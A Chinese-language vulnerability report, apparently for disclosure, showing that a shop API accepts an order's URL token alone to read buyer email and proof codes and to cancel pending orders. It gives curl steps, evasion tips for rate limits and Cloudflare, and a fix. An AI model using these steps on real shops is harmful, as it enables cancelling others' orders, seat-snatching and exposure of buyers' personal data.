# 订单 token 单凭据：免鉴权取消/读取他人订单

## 前置条件
- 持有目标订单的 32 位 base62 token（订单结果页 URL `/shop/orders/{token}` 的路径段；会进入浏览器历史、Referer、代理日志，或随分享链接发给客服/朋友）。
- 订单处于待付款（pending）。
- 无需登录、Cookie、lookup_pass、购买凭证 proof、验证码，也无需受害者配合。

## 步骤

1) 选一个可售空位并自建测试单（仅用于复现）：
```bash
curl -s 'https://<HOST>/shop/cars?code='          # 记录某 team 的 short 席位 status=free/selectable=true
curl -s -X POST 'https://<HOST>/shop/locks' -H 'Content-Type: application/json' \
  -d '{"team_id":5,"seat_kind":"short","email":"<EMAIL>"}'
curl -s -X POST 'https://<HOST>/shop/quote' -H 'Content-Type: application/json' \
  -d '{"team_id":5,"seat_kind":"short","months":1,"code":"","tax_included":false}'
curl -s -X POST 'https://<HOST>/shop/orders' -H 'Content-Type: application/json' \
  -d '{"team_id":5,"seat_kind":"short","email":"<EMAIL>","months":1,"code":"","expected_amount":"4.33","tax_included":false,"invoice":null}'
# → {"success":true,"order_url":"/shop/orders/<TOKEN>","out_trade_no":"T..."}
```

2) 下单后座位被占：
```bash
curl -s 'https://<HOST>/shop/cars?code='
# → 该席位 {"status":"payment","status_label":"有人正在付款","selectable":false}
```

3) 无任何 Cookie 读取订单状态（泄露买家邮箱与凭证码）：
```bash
curl -sk 'https://<HOST>/shop/orders/<TOKEN>/status'
# → 200 {"success":true,"order":{"stage":"pending","email":"<买家邮箱>","amount":"4.33","can_pay":true,"proof_code":"..."}}
```

4) 无任何 Cookie 关闭订单：
```bash
curl -sk -X POST 'https://<HOST>/shop/orders/<TOKEN>/close' \
  -H 'Content-Type: application/json' -d '{}'
# → 200 {"success":true,"message":"已取消","order":{"stage":"closed","title":"订单已关闭","email":"<买家邮箱>","amount":"4.33","can_pay":false,"proof_code":"..."}}
```

5) 复核终态与座位释放：
```bash
curl -sk 'https://<HOST>/shop/orders/<TOKEN>/status'
# → 200 {"stage":"closed","title":"订单已关闭","can_pay":false}（原 pay_url 作废，不可再付）
curl -s 'https://<HOST>/shop/cars?code='
# → 该席位 {"status":"free","selectable":true}（可立刻重新锁座/下单）
```

6) 幂等与跨会话：
```bash
# 重复 close → 200 {"success":true,"message":"已经取消过了"}
# 换一个从未创建该订单的独立会话/token 持有者 → 同样 200
```

7) 同族免鉴权面（隐私读取）：
```bash
curl -sk 'https://<HOST>/shop/orders/<TOKEN>/invoice'
# → 200 {"success":true,"order_id":82,"order_email":"<买家邮箱>","amount":"130.00",...}
```

## 判据（缺一不算成立）
- 无 Cookie 的 close 返回 200 + `success:true` + `message:"已取消"`。
- 订单 `stage` 从 pending 变 closed，`can_pay:false`；再次查询保持 closed。
- 座位状态 free → payment → free（释放可被第三方立即锁定）。
- 响应体明文回显买家 `email` 与 `proof_code`。
- 对照：无 token 的 `/shop/my-orders?email=` 返回 403，说明 token 是唯一且不足的凭据。

## 常见失败原因
- token 长度/字符集不对 → 404。
- 订单已付款/已退款/已关闭 → close 拒绝或返回“已经取消过了”（后者本身也是缺陷证据）。
- 请求过快触发 nginx 429 → 间隔 3–4s。
- Cloudflare 拦空 UA → 使用浏览器 UA。
- 座位已被他人占用 → 换一个 `selectable:true` 的 team/seat_kind。

## 影响
任何拿到订单链接的人可取消他人待付款订单、释放座位后立即抢锁（与 `/shop/locks` 组合成抢位链）、批量阻断正常交易；同时可读取买家邮箱、金额与购买凭证码。修复：close/status/invoice 必须绑定下单会话或 lookup_pass/proof，订单 token 不能作为唯一凭据；取消操作加二次确认与归属校验。